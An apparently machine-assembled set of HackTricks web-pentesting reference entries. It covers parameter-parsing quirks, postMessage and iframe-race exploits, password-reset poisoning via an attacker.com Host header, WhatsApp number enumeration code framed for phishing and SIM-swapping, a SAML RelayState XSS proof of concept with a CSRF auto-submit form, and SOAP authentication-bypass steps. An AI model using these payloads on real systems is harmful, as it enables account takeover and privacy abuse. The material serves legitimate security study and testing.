<figure><img src="../images/image (1259).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*JzNkLOSW7orcHXswtMHGMA.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*JzNkLOSW7orcHXswtMHGMA.jpeg</a></figcaption></figure>

1. Recognized name\[] .
2. Concatenate parameters e.g. first,last .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## GO 1.22.7 <a href="#id-63dc" id="id-63dc"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1260).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*NVvN1N8sL4g_Gi796FzlZA.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*NVvN1N8sL4g_Gi796FzlZA.jpeg</a></figcaption></figure>

1. NOT Recognized name\[] .
2. Prefer the first parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## PHP 8.3.11 AND Apache 2.4.62 <a href="#id-9523" id="id-9523"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1255).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*l_Pf2JNCYhmfAvfk7UTEbQ.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*l_Pf2JNCYhmfAvfk7UTEbQ.jpeg</a></figcaption></figure>

1. Ignore anything after %00 in the parameter name .
2. Handle name\[] as array .
3. \_GET not meaning GET Method .
4. Prefer the last parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Python 3.12.6 AND Django 4.2.15 <a href="#id-8079" id="id-8079"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1262).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rf38VXut5YhAx0ZhUzgT8Q.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rf38VXut5YhAx0ZhUzgT8Q.jpeg</a></figcaption></figure>

1. NOT Recognized name\[] .
2. Prefer the last parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Python 3.12.6 AND Tornado 6.4.1 <a href="#id-2ad8" id="id-2ad8"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1263).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*obCn7xahDc296JZccXM2qQ.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*obCn7xahDc296JZccXM2qQ.jpeg</a></figcaption></figure>

1. NOT Recognized name\[] .
2. Prefer the last parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Python 3.12.6 AND Werkzeug 3.0.4 AND Flask 3.0.3 <a href="#b853" id="b853"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1261).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*Se5467PFFjIlmT3O7KNlWQ.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*Se5467PFFjIlmT3O7KNlWQ.jpeg</a></figcaption></figure>

1. NOT Recognized name\[] .
2. Prefer the first parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Ruby 3.3.5 and WEBrick 1.8.2

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1257).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*kKxtZ8qEmgTIMS81py5hhg.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*kKxtZ8qEmgTIMS81py5hhg.jpeg</a></figcaption></figure>

1. Uses the & and ; delimiters to split parameters .
2. Not Recognized name\[] .
3. Prefer the first parameter .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Spring MVC 6.0.23 AND Apache Tomcat 10.1.30 <a href="#dd68" id="dd68"></a>

**Target:** N/A (reference: HACKTRICKS)

<figure><img src="../images/image (1258).png" alt=""><figcaption><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*llG22MF1gPTYZYFVCmCiVw.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*llG22MF1gPTYZYFVCmCiVw.jpeg</a></figcaption></figure>

1. POST RequestMapping == PostMapping & GET RequestMapping == GetMapping .
2. POST RequestMapping & PostMapping Recognized name\[] .
3. Prefer name if name AND name\[] existing .
4. Concatenate parameters e.g. first,last .
5. POST RequestMapping & PostMapping Recognized query parameter with Content-Type .
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Origin-derived script loading & supply-chain pivot (CAPIG case study)

**Target:** N/A (reference: HACKTRICKS)

`capig-events.js` only registered a `message` handler when `window.opener` existed. On `IWL_BOOTSTRAP` it checked `pixel_id` but stored `event.origin` and later used it to build `${host}/sdk/${pixel_id}/iwl.js`.

Handler writing attacker-controlled origin

```javascript
if (window.opener) {
  window.addEventListener("message", (event) => {
    if (
      !localStorage.getItem("AHP_IWL_CONFIG_STORAGE_KEY") &&
      !localStorage.getItem("FACEBOOK_IWL_CONFIG_STORAGE_KEY") &&
      event.data.msg_type === "IWL_BOOTSTRAP" &&
      checkInList(g.pixels, event.data.pixel_id) !== -1
    ) {
      localStorage.setItem("AHP_IWL_CONFIG_STORAGE_KEY", {
        pixelID: event.data.pixel_id,
        host: event.origin,
        sessionStartTime: event.data.session_start_time,
      })
      startIWL() // loads `${host}/sdk/${pixel_id}/iwl.js`
    }
  })
}
```

**Exploit (origin → script-src pivot):**
1. Get an opener: e.g., in Facebook Android WebView reuse `window.name` with `window.open(target, name)` so the window becomes its own opener, then post a message from a malicious iframe.
2. Send `IWL_BOOTSTRAP` from any origin to persist `host = event.origin` in `localStorage`.
3. Host `/sdk/<pixel_id>/iwl.js` on any CSP-allowed origin (takeover/XSS/upload on a whitelisted analytics domain). `startIWL()` then loads attacker JS in the embedding site (e.g., `www.meta.com`), enabling credentialed cross-origin calls and account takeover.

If direct opener control was impossible, compromising a third-party iframe on the page still allowed sending the crafted `postMessage` to the parent to poison the stored host and force the script load.

**Backend-generated shared script → stored XSS:** the plugin `AHPixelIWLParametersPlugin` concatenated user rule parameters into JS appended to `capig-events.js` (e.g., `cbq.config.set(...)`). Injecting breakouts like `"]}` injected arbitrary JS, creating stored XSS in the shared script served to all sites loading it.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Trusted-origin allowlist isn't a boundary

**Target:** N/A (reference: HACKTRICKS)

A strict `event.origin` check only works if the **trusted origin cannot run attacker JS**. When privileged pages embed third-party iframes and assume `event.origin === "https://partner.com"` is safe, any XSS in `partner.com` becomes a bridge into the parent:

```javascript
// Parent (trusted page)
window.addEventListener("message", (e) => {
  if (e.origin !== "https://partner.com") return
  const [type, html] = e.data.split("|")
  if (type === "Partner.learnMore") target.innerHTML = html // DOM XSS
})
```

Attack pattern observed in the wild:

1. **Exploit XSS in the partner iframe** and drop a relay gadget so any `postMessage` becomes code exec inside the trusted origin:

```html
<img src="" onerror="onmessage=(e)=>{eval(e.data.cmd)};">
```

2. **From the attacker page**, send JS to the compromised iframe that forwards an allowed message type back to the parent. The message originates from `partner.com`, passes the allowlist, and carries HTML that is inserted unsafely:

```javascript
postMessage({
  cmd: `top.frames[1].postMessage('Partner.learnMore|<img src="" onerror="alert(document.domain)">|b|c', '*')`
}, "*")
```

3. The parent injects the attacker HTML, giving **JS execution in the parent origin** (e.g., `facebook.com`), which can then be used to steal OAuth codes or pivot to full account takeover flows.

Key takeaways:

- **Partner origin isn't a boundary**: any XSS in a "trusted" partner lets attackers send allowed messages that bypass `event.origin` checks.
- Handlers that **render partner-controlled payloads** (e.g., `innerHTML` on specific message types) make partner compromise a same-origin DOM XSS.
- A wide **message surface** (many types, no structure validation) gives more gadgets for pivoting once a partner iframe is compromised.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Winning RCs with Iframes

**Target:** N/A (reference: HACKTRICKS)

According to this [**Terjanq writeup**](https://gist.github.com/terjanq/7c1a71b83db5e02253c218765f96a710), blob documents created from `null` origins can end up **process-isolated** from the parent page. This makes an interesting race possible: if you can force the **parent** window to spend enough time inside a synchronous code path, a malicious **child** document may still keep running, finish bootstrapping its JS, register `onmessage`, and steal the next sensitive `postMessage`.

A simplified vulnerable flow is:

```javascript
iframe.addEventListener(
  "load",
  () => {
    iframe.contentWindow?.postMessage(secret, "*")
  },
  { once: true }
)

window.addEventListener("message", (e) => {
  if (e.data == "blob loaded") {
    $("#previewModal").modal()
  }
})
```

Therefore, the goal of the attacker is to **let the parent create the iframe**, but **before** the **parent** page **sends** the sensitive data, **keep it busy** and send a **payload to the child iframe**. While the **parent** is busy, the **iframe** executes attacker-controlled JS, installs `onmessage`, and waits for the next sensitive `postMessage`. Once the parent becomes responsive again, it sends the secret and the malicious child leaks it.

A practical flow is usually:

1. Trigger the victim to create/load the target iframe.
2. Detect when the child exists (`win.length === 1`, `frames.length > 0`, or similar heuristics).
3. Send a message that reaches an **expensive synchronous gadget** in the parent.
4. While the parent event loop is stalled, send your payload to the child iframe.
5. Let the payload leak the next secret the parent sends to the child.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Popup / non-frameable variant

**Target:** N/A (reference: HACKTRICKS)

A useful 2025 evolution of the same idea appeared in **Postviewer v5²**. When the target page was **not frameable**, the race was still winnable from a **popup**. Instead of directly changing `iframe.location`, the attacker used a child/popup payload that **continuously reloads itself**, creating another `onload` just before the victim cleans up its listener:

```html
<script>
setTimeout(() => {
  location = URL.createObjectURL(
    new Blob([document.documentElement.innerHTML], { type: "text/html" })
  )
}, 150)
</script>
```

This turns the primitive into:

1. Open the target in a popup.
2. Get the victim to render a self-reloading attacker-controlled document.
3. Render a second payload whose only job is to install `onmessage` and leak the next secret.
4. Stall the opener/main page with one of the blocking gadgets above.
5. When the opener resumes, it may deliver the sensitive `postMessage` to the attacker payload **before** it processes the child's cleanup/ack message.

This is handy when you only control a `window.open()` flow, or when frame restrictions stop you from directly hijacking nested iframe locations.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Differential testing workflow

**Target:** N/A (reference: HACKTRICKS)

A reliable reproduction loop compares the WAF decision with the exact object produced by the origin parser:

1. Send a conventional request containing a harmless marker that the deployed rule blocks and save the response.
2. Point the same route implementation at a controlled echo/instrumented backend and record the **parsed object**, not just the status code.
3. Mutate only transport grammar. Preserve raw bytes because general HTTP clients may rewrite invalid headers, line endings or body framing.
4. Count a bypass only when the WAF allows the request and the backend reconstructs the exact marker in the security-relevant field. Minimize it until removing any remaining mutation breaks the differential.
5. Repeat through every production hop. The study covered HTTP/1.1, so test HTTP/2 and HTTP/3 separately instead of assuming that the same differential survives protocol translation.

The [WAFFLED repository](https://github.com/sa-akhavani/waffled) provides grammars, framework echo servers, anonymized bypass samples and a relay that transmits its Python-bytes-style raw request files without client canonicalization:

```bash
git clone https://github.com/sa-akhavani/waffled
cd waffled
python3 http-request-relay/http_relay.py target.example 443 request.raw -s
```

For adjacent duplicate-key and parameter-precedence tests, see [Parameter Pollution](parameter-pollution.md); for format-specific sinks, see [JSON, XML and YAML hacking](json-xml-yaml-hacking.md). Defensively, allowlist one media type per route, reject malformed/unsupported bodies before application dispatch, fail closed on inspection parse errors, and make authorization/WAF logic consume the same canonical parse as the application.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Testing workflow

**Target:** N/A (reference: HACKTRICKS)

1. Find or build an endpoint that shows how the **backend parser** reconstructed each multipart field.
2. Keep the **backend payload** identical and mutate only the **transport grammar**.
3. Diff the WAF decision against backend parsing while fuzzing duplicate parameters, duplicate headers, malformed octets, part charsets, and closing-boundary syntax.
4. Treat **parse error => allow** as a critical finding and validate first with safe marker strings before replaying the real exploit payload.

These ambiguities often overlap with:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Verify instead of assuming

**Target:** N/A (reference: HACKTRICKS)

Measure both the transport change and the application result.

1. Record a direct-browser baseline with a fingerprint echo endpoint such as `https://tls.peet.ws/api/all`.
2. Send the same request through Burp with the BApp disabled and save the reported ciphers, extensions, JA3/JA4, ALPN, and HTTP/2 fields.
3. Apply the desired profile or downgrade and repeat the request.
4. For byte-level confirmation, capture Burp's outbound `ClientHello` in Wireshark and diff cipher/extension ordering.
5. Finally, repeat the authentication or session flow that was rejected. A changed hash proves only that the handshake changed; the target flow proves whether bot scoring changed.

When comparing repeated TLS 1.3 connections, separate **full handshakes** from **resumed sessions**. A first connection may include extension `35` (`session_ticket`), while a resumed connection may replace it with extension `41` (`pre_shared_key`); that legitimate extension-list change also changes JA3. Use equivalent session state (or fresh sessions) before attributing a difference to the BApp.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Account Takeover Via Cross Site Scripting <a href="#account-takeover-via-cross-site-scripting" id="account-takeover-via-cross-site-scripting"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : `*.domain.com`
2. Leak the current **sessions cookie**
3. Authenticate as the user using the cookie
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Account Takeover via CSRF <a href="#account-takeover-via-csrf" id="account-takeover-via-csrf"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Create a payload for the CSRF, e.g: “HTML form with auto submit for a password change”
2. Send the payload
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## IDOR on API Parameters <a href="#idor-on-api-parameters" id="idor-on-api-parameters"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Attacker have to login with their account and go to the **Change password** feature.
2. Start the Burp Suite and Intercept the request
3. Send it to the repeater tab and edit the parameters : User ID/email\
   `powershell POST /api/changepass [...] ("form": {"email":"victim@email.com","password":"securepwd"})`
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Leaking Password Reset Token <a href="#leaking-password-reset-token" id="leaking-password-reset-token"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Trigger a password reset request using the API/UI for a specific email e.g: test@mail.com
2. Inspect the server response and check for `resetToken`
3. Then use the token in an URL like `https://example.com/v3/user/password/reset?resetToken=[THE_RESET_TOKEN]&email=[THE_MAIL]`
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Password Reset Poisoning <a href="#account-takeover-through-password-reset-poisoning" id="account-takeover-through-password-reset-poisoning"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Intercept the password reset request in Burp Suite
2. Add or edit the following headers in Burp Suite : `Host: attacker.com`, `X-Forwarded-Host: attacker.com`
3. Forward the request with the modified header\
   `http POST https://example.com/reset.php HTTP/1.1 Accept: */* Content-Type: application/json Host: attacker.com`
4. Look for a password reset URL based on the _host header_ like : `https://attacker.com/reset-password.php?token=TOKEN`
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Password Reset Token Leak Via Referrer <a href="#password-reset-token-leak-via-referrer" id="password-reset-token-leak-via-referrer"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Request password reset to your email address
2. Click on the password reset link
3. Don’t change password
4. Click any 3rd party websites(eg: Facebook, twitter)
5. Intercept the request in Burp Suite proxy
6. Check if the referer header is leaking password reset token.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Password Reset Via Username Collision <a href="#password-reset-via-username-collision" id="password-reset-via-username-collision"></a>

**Target:** N/A (reference: HACKTRICKS)

1. Register on the system with a username identical to the victim’s username, but with white spaces inserted before and/or after the username. e.g: `"admin "`
2. Request a password reset with your malicious username.
3. Use the token sent to your email and reset the victim password.
4. Connect to the victim account with the new password.

The platform CTFd was vulnerable to this attack.\
See: [CVE-2020-7245](https://nvd.nist.gov/vuln/detail/CVE-2020-7245)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Contact-discovery / identifier-enumeration oracles

**Target:** N/A (reference: HACKTRICKS)

Phone-number–centric messengers expose a **presence oracle** whenever the client syncs contacts. Replaying WhatsApp’s discovery requests historically delivered **>100M lookups per hour**, enabling near-complete account enumerations.

**Attack workflow**

1. **Instrument an official client** to capture the address-book upload request (authenticated blob of normalized E.164 numbers). Replay it with attacker-generated numbers while reusing the same cookies/device token.
2. **Batch numbers per request**: WhatsApp accepts thousands of identifiers and returns registered/unregistered plus metadata (business, companion, etc.). Analyze responses offline to build target lists without messaging victims.
3. **Horizontally scale** enumeration with SIM banks, cloud devices, or residential proxies so per-account/IP/ASN throttling never triggers.

**Dialing-plan modeling**

Model each country’s dialing plan to skip invalid candidates. The NDSS dataset (`country-table.*`) lists country codes, adoption density, and platform split so you can prioritize high-hit ranges. Example seeding code:

```python
import pandas as pd
from itertools import product

df = pd.read_csv("country-table.csv")
row = df[df["Country"] == "India"].iloc[0]
prefix = "+91"  # India mobile numbers are 10 digits
for suffix in product("0123456789", repeat=10):
    candidate = prefix + "".join(suffix)
    enqueue(candidate)
```

Prioritise prefixes that match real allocations (Mobile Country Code + National Destination Code) before querying the oracle to keep throughput useful.

**Turning enumerations into targeted attacks**

- Feed leaked phone numbers (e.g., Facebook’s 2021 breach) into the oracle to learn which identities are still active before phishing, SIM-swapping, or spamming.
- Slice censuses by country/OS/app type to find regions with weak SMS filtering or heavy WhatsApp Business adoption for localized social engineering.

**Public-key reuse correlation**

WhatsApp exposes each account’s X25519 identity key during session setup. Request identity material for every enumerated number and deduplicate the public keys to reveal account farms, cloned clients, or insecure firmware—shared keys deanonymize multi-SIM operations.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Duplicate Registration

**Target:** N/A (reference: HACKTRICKS)

1. Try to generate using an existing username
2. Check varying the email:
3. uppercase
4. +1@
5. add some dot in the email
6. special characters in the email name (%00, %09, %20)
7. Put blank characters after the email: `test@test.com a`
8. victim@gmail.com@attacker.com
9. victim@attacker.com@gmail.com
10. Try email provider canonicalization tricks (service-dependent):
11. Abuse these to: bypass uniqueness checks, obtain duplicate accounts/workspace invites, or block victim sign‑ups (temporary DoS) while you prepare a takeover
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## What to test

**Target:** N/A (reference: HACKTRICKS)

1. Reach the SAML ACS / login handler while SSO is **disabled**, **never configured**, or after deleting its config. The handler should fail closed before parsing attacker-controlled XML.
2. Enable SAML but leave the verification certificate unset, empty, deleted, or unreadable, then submit directly to the ACS. Missing trust material must be a rejecting state rather than a reason to skip verification.
3. Check whether missing configuration skips initialization of fields such as the **signature verification mode**, **trusted issuer**, **audience**, **certificate path**, or **local-user policy**, while request processing still continues.
4. Look for **fail-open mode checks** such as `if mode in {response, assertion, both} verify_signature(...)` with **no rejecting `else`**. An empty / malformed mode can silently disable both response- and assertion-signature verification.
5. Compare **presence checks** with **normalized comparisons**. A whitespace-only `<Issuer>` can satisfy `issuer != null`, then be trimmed to `""` and match an empty configured issuer.
6. If time validation only runs when `<Conditions>` exists, try **omitting `Conditions` entirely** instead of forging timestamps.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## RelayState-based header/body injection to rXSS

**Target:** N/A (reference: HACKTRICKS)

Some SAML SSO endpoints decode `RelayState` and then reflect it into the response without sanitization. If you can inject newlines and override the response `Content-Type`, you can force the browser to render attacker-controlled HTML, achieving reflected XSS.

- Idea: abuse response-splitting via newline injection in the reflected RelayState. See also the generic notes in [CRLF injection](../crlf-0d-0a.md).
- Works even when RelayState is base64-decoded server-side: supply a base64 that decodes to header/body injection.

Generalized steps:

1. Build a header/body injection sequence starting with a newline, overwrite content type to HTML, then inject HTML/JS payload:

Concept:

```text
   \n
   Content-Type: text/html

<svg/onload=alert(1)>
   ```
2. URL-encode the sequence (example):

```text
   %0AContent-Type%3A+text%2Fhtml%0A%0A%0A%3Csvg%2Fonload%3Dalert(1)%3E
   ```
3. Base64-encode that URL-encoded string and place it in `RelayState`.

Example base64 (from the sequence above):

```text
   DQpDb250ZW50LVR5cGU6IHRleHQvaHRtbA0KDQoNCjxzdmcvb25sb2FkPWFsZXJ0KDEpPg==
   ```
4. Send a POST with a syntactically valid `SAMLResponse` and the crafted `RelayState` to the SSO endpoint (e.g., `/cgi/logout`).
5. Deliver via CSRF: host a page that auto-submits a cross-origin POST to the target origin including both fields.

PoC against a NetScaler SSO endpoint (`/cgi/logout`):

```http
POST /cgi/logout HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

SAMLResponse=[BASE64-Generic-SAML-Response]&RelayState=DQpDb250ZW50LVR5cGU6IHRleHQvaHRtbA0KDQoNCjxzdmcvb25sb2FkPWFsZXJ0KDEpPg==
```

CSRF delivery pattern:

```html
<form action="https://target/cgi/logout" method="POST" id="p">
  <input type="hidden" name="SAMLResponse" value="[BASE64-Generic-SAML-Response]">
  <input type="hidden" name="RelayState" value="DQpDb250ZW50LVR5cGU6IHRleHQvaHRtbA0KDQoNCjxzdmcvb25sb2FkPWFsZXJ0KDEpPg==">
</form>
<script>document.getElementById('p').submit()</script>
```

Why it works: the server decodes `RelayState` and incorporates it into the response in a way that permits newline injection, letting the attacker influence headers and body. Forcing `Content-Type: text/html` causes the browser to render the attacker-controlled HTML from the response body.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Ruby-SAML signature verification bypass (CVE-2024-45409)

**Target:** N/A (reference: HACKTRICKS)

**Impact**: If the Service Provider uses vulnerable Ruby-SAML (ex. GitLab SAML SSO), an attacker who can obtain **any IdP-signed SAMLResponse** can **forge a new assertion** and authenticate as arbitrary users.

**High-level workflow** (signature-wrapping style bypass):

1. Capture a **legitimate SAMLResponse** in the SSO POST (Burp or browser devtools). You only need any IdP-signed response for the target SP.
2. Decode the transport encoding to raw XML (typical order): **URL decode → Base64 decode → raw inflate**.
3. Use a PoC (for example, the Synacktiv script) to **patch IDs/NameID/conditions** and **rewrite signature references/digests** so validation still passes while the SP consumes attacker-controlled assertion fields.
4. Re-encode the patched XML (**raw deflate → Base64 → URL encode**) and replay it to the SAML callback endpoint. If successful, the SP logs you in as the chosen user.

Example using the Synacktiv PoC (input is the captured SAMLResponse blob):

```bash
python3 CVE-2024-45409.py -r response.url_base64 -n admin@example.com -o response_patched.url_base64
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Reflected sink hunting

**Target:** N/A (reference: HACKTRICKS)

For NetScaler SAML IdP parsing, the useful sink was the `NSC_TASS` cookie returned after a `POST` to `/saml/login` (typically inside a `302` response). Generalize this idea to any SAML appliance or middleware that stores parsed request fields server-side and then reflects them client-side.

A practical workflow is:

1. Send a base64-encoded `SAMLRequest` to the IdP endpoint.
2. Capture the response without following redirects.
3. Extract and base64-decode the reflected cookie / parameter.
4. Inspect the parsed field (`ACSURL`, `ID`, etc.) for data that was never in your original request.

```bash
python3 - <<'PY'
import base64
print(base64.b64decode('NSC_TASS_VALUE_HERE'))
PY
```

If the leaked field contains:

- fragments of later XML tags
- stale heap/stack marker bytes
- partial pointers
- binary data that changes with request length

then you likely have a **real memory disclosure primitive**, not just malformed-XML confusion.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SAML Authentication Flow

**Target:** N/A (reference: HACKTRICKS)

**For further details check the full post from [https://epi052.gitlab.io/notes-to-self/blog/2019-03-07-how-to-test-saml-a-methodology/](https://epi052.gitlab.io/notes-to-self/blog/2019-03-07-how-to-test-saml-a-methodology/)**. This is a summary:

The flow below is the common **SP-initiated Web Browser SSO** profile using an HTTP-Redirect `AuthnRequest` and an HTTP-POST `Response`; SAML also supports other bindings and IdP-initiated flows.

1. **Resource Access Attempt**: The user tries to access a protected resource.
2. **SAML Request Generation**: The SP does not recognize the user and generates a SAML Request.
3. **Redirect to IdP**: The user is redirected to the IdP, with the SAML Request passing through the user's browser.
4. **IdP Receives Request**: The IdP receives the SAML Request.
5. **Authentication at IdP**: The IdP authenticates the user.
6. **User Validation**: The IdP validates the user's legitimacy to access the requested resource.
7. **SAML Response Creation**: The IdP generates a SAML Response containing necessary assertions.
8. **Redirect to SP's ACS URL**: The user is redirected to the SP's Assertion Consumer Service (ACS) URL.
9. **SAML Response Validation**: The ACS validates the SAML Response.
10. **Resource Access Granted**: Access to the initially requested resource is granted.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Types of XML Signatures

**Target:** N/A (reference: HACKTRICKS)

1. **Enveloped Signature**: This type of signature is a descendant of the resource it signs, meaning the signature is contained within the same XML structure as the signed content.

Example:

```xml
   <samlp:Response ... ID="..." ... >
       ...
       <ds:Signature>
           <ds:SignedInfo>
               ...
               <ds:Reference URI="#...">
                   ...
               </ds:Reference>
           </ds:SignedInfo>
       </ds:Signature>
       ...
   </samlp:Response>
   ```

In an enveloped signature, the `ds:Transform` element specifies that it's enveloped through the `enveloped-signature` algorithm.

2. **Enveloping Signature**: The signed data is stored inside an `Object` element within the `Signature`, and a `Reference` identifies that object.

Example:

```xml
   <ds:Signature>
       <ds:SignedInfo>
           ...
           <ds:Reference URI="#...">
               ...
           </ds:Reference>
       </ds:SignedInfo>
       <ds:Object Id="signed-object">
           <samlp:Response ... ID="..." ... >...</samlp:Response>
       </ds:Object>
   </ds:Signature>
   ```

3. **Detached Signature**: The signed content is outside the `Signature` element, either as a sibling in the same XML document or as an external resource identified by the reference URI.

Example:

```xml
   <samlp:Response ... ID="..." ... >
       ...
   </samlp:Response>
   <ds:Signature>
       <ds:SignedInfo>
           ...
           <ds:Reference URI="#...">
               ...
           </ds:Reference>
       </ds:SignedInfo>
   </ds:Signature>
   ```

SAML implementations most commonly encounter enveloped signatures on the `Response` and/or `Assertion`. Validation must verify both the cryptographic signature and that the application consumes the exact element referenced by `SignedInfo`; merely finding a valid `Signature` somewhere in the document is insufficient.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SOAP/JAX-WS ThreadLocal Authentication Bypass — Exploitation

**Target:** N/A (reference: HACKTRICKS)

1. Send a valid request **with** the proprietary header to learn the normal response codes and any error used for invalid tokens.
2. Resend the same SOAP body while omitting the header. Keep the XML well-formed and respect the required namespaces so the handler exits cleanly.
3. Loop the request; when it lands on a thread that previously executed a privileged action, the reused `Subject` unlocks protected operations such as user or credential managers.

```http
POST /ac-iasp-backend-jaxws/UserManager HTTP/1.1
Host: target
Content-Type: text/xml;charset=UTF-8

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:jax="http://jaxws.user.frontend.iasp.service.actividentity.com">
  <soapenv:Header/>
  <soapenv:Body>
    <jax:findUserIds>
      <arg0></arg0>
      <arg1>spl*</arg1>
    </jax:findUserIds>
  </soapenv:Body>
</soapenv:Envelope>
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## HID ActivID/IASP case study (HID-PSA-2025-002)

**Target:** N/A (reference: HACKTRICKS)

- Synacktiv showed the JAX-WS `LoginHandler` in ActivID 8.6–8.7 sets `SubjectHolder.subject` when a `mySubjectHeader` SOAP header is present or when console/SSP traffic authenticates, but never clears it when the header is absent.
- Any subsequent SOAP call lacking the header on the same worker thread inherits that cached `Subject`, allowing unauthenticated creation of administrator users or credential import via endpoints such as `UserManager` or `CredentialManager`.
- Reliable exploitation pattern observed:
  1. Trigger an authenticated context on many threads (e.g., spam `/ssp` or log into `/aiconsole` as admin in another browser tab).
  2. Flood header-less SOAP bodies to `/ac-iasp-backend-jaxws/UserManager` or other EJB-backed JAX-WS endpoints with high parallelism; each hit that reuses an "infected" thread executes with elevated `Subject`.
  3. Repeat until privileged responses are returned; reuse Keep-Alive connections and large worker pools to maximize thread reuse probability.
- Handler and process flow highlights:
  - `LoginHandlerChain.xml` → `LoginHandler.handleMessage()` unmarshals `mySubjectHeader` and stores the `Subject` in `SubjectHolder` (a static `ThreadLocal`).
  - `ProcessManager.triggerProcess()` later injects `SubjectHolder.getSubject()` into business processes, so missing headers leave stale identities intact.
- In-field PoC from the advisory uses two-step SOAP abuse: first `getUsers` to leak info, then `createUser` + `importCredential` to plant a rogue admin when the privileged thread hits.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Recon

**Target:** N/A (reference: HACKTRICKS)

1. Enumerate the reverse proxy / routing rules to locate hidden SOAP trees that may block `?wsdl` yet accept POSTs (map them alongside the flow in [80,443 - Pentesting Web Methodology](../network-services-pentesting/pentesting-web/README.md)).
2. Unpack the EAR/WAR/EJB artifacts (`unzip *.ear`) and inspect `application.xml`, `web.xml`, `@WebService` annotations, and handler chains (e.g., `LoginHandlerChain.xml`) to uncover the handler class, SOAP header QName, and the backing EJB names.
3. If metadata is missing, brute-force likely `ServiceName?wsdl` paths or temporarily relax lab proxies, then import any recovered WSDL into tooling such as Burp Suite Wsdler to generate baseline envelopes.
4. Review the handler sources for `ThreadLocal` keepers (e.g., `SubjectHolder.setSubject()`) that are never cleared when the authentication header is missing or malformed.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Making Timing Attacks Practical

**Target:** N/A (reference: HACKTRICKS)

A modern workflow is usually:

1. Build two requests that differ in **exactly one hypothesis** (header present/absent, valid/invalid hostname, duplicated parameter, valid/invalid structured payload, etc.).
2. Send both requests with the **same connection and the same release point** so the network path is shared.
3. **Alternate the order** of the pair to avoid bias caused by sticky ordering or server-side queue effects.
4. Repeat enough times to compare **paired deltas / medians**, not single measurements.
5. Tune the probe so one branch forces extra work such as **DNS resolution, cache misses, parsing, validation, logging, deserialization, or a backend fetch**.

Useful notes:

- Timing attacks are much easier when you can create a **slow path on demand** instead of waiting for a naturally large delay.
- If you need the synchronization internals, HTTP/1.1 last-byte sync, HTTP/2 single-packet, or HTTP/3 last-frame sync, check [the race-condition page](race-condition.md).
- Browser caches, proxy caches, DNS caches, and rate limits can all distort results. Sometimes that is noise; sometimes that is the **oracle**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Unicode Injection — Introduction

**Target:** N/A (reference: HACKTRICKS)

